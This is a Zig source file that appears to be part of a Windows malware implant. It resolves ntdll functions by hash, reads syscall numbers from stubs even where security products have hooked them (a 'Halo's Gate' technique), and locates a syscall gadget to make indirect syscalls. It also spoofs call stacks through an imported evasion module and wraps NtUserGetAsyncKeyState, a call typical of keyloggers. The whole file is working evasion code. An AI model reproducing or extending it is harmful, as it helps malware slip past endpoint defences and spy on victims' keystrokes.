const std = @import("std");
const common = @import("../common.zig");
const resolver = @import("../resolver.zig");
const hashes = @import("../definitions/HASHES.zig");
const dbg = common.dbg;

pub inline fn read_ssn(func: ?[*]const u8) ?u16 {
    const ptr = func orelse return null;

    // Pattern 1: Standard stub (mov r10, rcx; mov eax, ssn)
    // 4C 8B D1 B8 SSN_L SSN_H 00 00
    if (ptr[0] == 0x4C and ptr[1] == 0x8B and ptr[2] == 0xD1 and ptr[3] == 0xB8) {
        return @as(u16, @intCast(ptr[4])) | (@as(u16, @intCast(ptr[5])) << 8);
    }

    // Pattern 2: Hooked at start (E9 ... or other) but B8 is still there at offset 3
    if (ptr[3] == 0xB8 and ptr[6] == 0x00 and ptr[7] == 0x00) {
        return @as(u16, @intCast(ptr[4])) | (@as(u16, @intCast(ptr[5])) << 8);
    }

    // Pattern 3: Hooked at start, check a bit further
    if (ptr[6] == 0xB8 and ptr[9] == 0x00 and ptr[10] == 0x00) {
        return @as(u16, @intCast(ptr[7])) | (@as(u16, @intCast(ptr[8])) << 8);
    }

    return null;
}

//@critical
//@stage: 3
//@note: Dynamically extract SSN from NTDLL
pub inline fn HalosGate(func_addr: [*]const u8) ?u16 {
    // If we can read it directly, great.
    return read_ssn(func_addr);
}

var global_syscall_gadget: usize = 0;

pub fn getGlobalSyscallGadget() usize {
    if (global_syscall_gadget != 0) return global_syscall_gadget;

    // We search for a syscall instruction in ntdll.
    // We can pick a commonly used API like NtAllocateVirtualMemory.
    const addr = resolver.resolveAPI(hashes.H_NTDLL, hashes.H_NTALLOCATEVIRTUALMEMORY) orelse return 0;

    if (findSyscallGadget(@ptrCast(addr))) |gadget| {
        global_syscall_gadget = gadget;
        return gadget;
    }

    // Try NtClose if NtAllocateVirtualMemory is heavily hooked
    const addr2 = resolver.resolveAPI(hashes.H_NTDLL, hashes.H_NTCLOSE) orelse return 0;
    if (findSyscallGadget(@ptrCast(addr2))) |gadget| {
        global_syscall_gadget = gadget;
        return gadget;
    }

    return 0;
}

pub inline fn findSyscallGadget(func_addr: [*]const u8) ?usize {
    // Search for 0F 05 (syscall) within the first 64 bytes of the stub
    var i: usize = 0;
    while (i < 64) : (i += 1) {
        const b0 = func_addr[i];
        if (b0 == 0x0F) {
            const b1 = func_addr[i + 1];
            if (b1 == 0x05) {
                return @intFromPtr(func_addr + i);
            }
        }
    }
    return null;
}

const stack_spoof = @import("../evasion/stack_spoof.zig");

extern fn DoSyscall(ssn: u16, gadget: usize, arg_count: usize, args_ptr: [*]const usize) usize;
extern fn SpoofCall(ssn: usize, target: usize, gadget: usize, arg_count: usize, args_ptr: [*]const usize, spoof_data: *stack_spoof.SpoofData) usize;

var cached_spoof_template: ?stack_spoof.SpoofData = null;

//@critical
//@stage: 3
//@note: Indirect syscall execution with Deep Stack Spoofing support
pub inline fn callSyscall(comptime dll_hash: u32, comptime func_hash: u32, args: anytype) usize {
    const addr = resolver.resolveAPI(dll_hash, func_hash) orelse {
        dbg("Failed to resolve API hash: 0x{X}", .{func_hash});
        return 0xC0000001;
    };
    const ssn = HalosGate(@ptrCast(addr)) orelse {
        dbg("Failed to find SSN for API hash: 0x{X}", .{func_hash});
        return 0xC0000002;
    };

    var gadget_addr = getGlobalSyscallGadget();
    if (gadget_addr == 0) {
        gadget_addr = findSyscallGadget(@ptrCast(addr)) orelse {
            dbg("Failed to find syscall gadget for API hash: 0x{X}", .{func_hash});
            return 0xC0000003;
        };
    }

    const ArgType = @TypeOf(args);
    const arg_count = std.meta.fields(ArgType).len;

    var syscall_args: [12]usize = undefined;
    inline for (std.meta.fields(ArgType), 0..) |field, i| {
        if (i < 12) {
            const val = @field(args, field.name);
            syscall_args[i] = switch (@typeInfo(@TypeOf(val))) {
                .pointer, .optional => @intFromPtr(val),
                .int, .comptime_int => @as(usize, @intCast(val)),
                .@"enum" => @as(usize, @intCast(@intFromEnum(val))),
                .bool => if (val) 1 else 0,
                .error_set => @as(usize, @intCast(@intFromError(val))),
                else => |t| @compileError("Unsupported argument type: " ++ @tagName(t)),
            };
        }
    }

    // Optimization: Initialize spoof template once to avoid heavy module scanning
    if (cached_spoof_template == null) {
        var template = std.mem.zeroes(stack_spoof.SpoofData);
        stack_spoof.setupSyntheticStack(&template) catch {
            // Fallback if setup fails
            return DoSyscall(ssn, gadget_addr, arg_count, &syscall_args);
        };
        cached_spoof_template = template;
    }

    var spoof_data = cached_spoof_template.?;
    
    // Fill in the dynamic parts for this specific call
    spoof_data.ssn = ssn;
    spoof_data.target_api = 0; // 0 indicates a syscall
    spoof_data.syscall_gadget = gadget_addr;
    
    return SpoofCall(@as(usize, ssn), 0, gadget_addr, arg_count, &syscall_args, &spoof_data);
}

pub fn NtQuerySystemInformation(system_info_class: u32, system_info: ?*anyopaque, system_info_len: u32, return_len: ?*u32) usize {
    return callSyscall(hashes.H_NTDLL, comptime hashes.additiveHash("NtQuerySystemInformation"), .{ system_info_class, system_info, system_info_len, return_len });
}

pub fn NtUserGetAsyncKeyState(vKey: i32) usize {
    return callSyscall(hashes.H_WIN32U, comptime hashes.additiveHash("NtUserGetAsyncKeyState"), .{vKey});
}
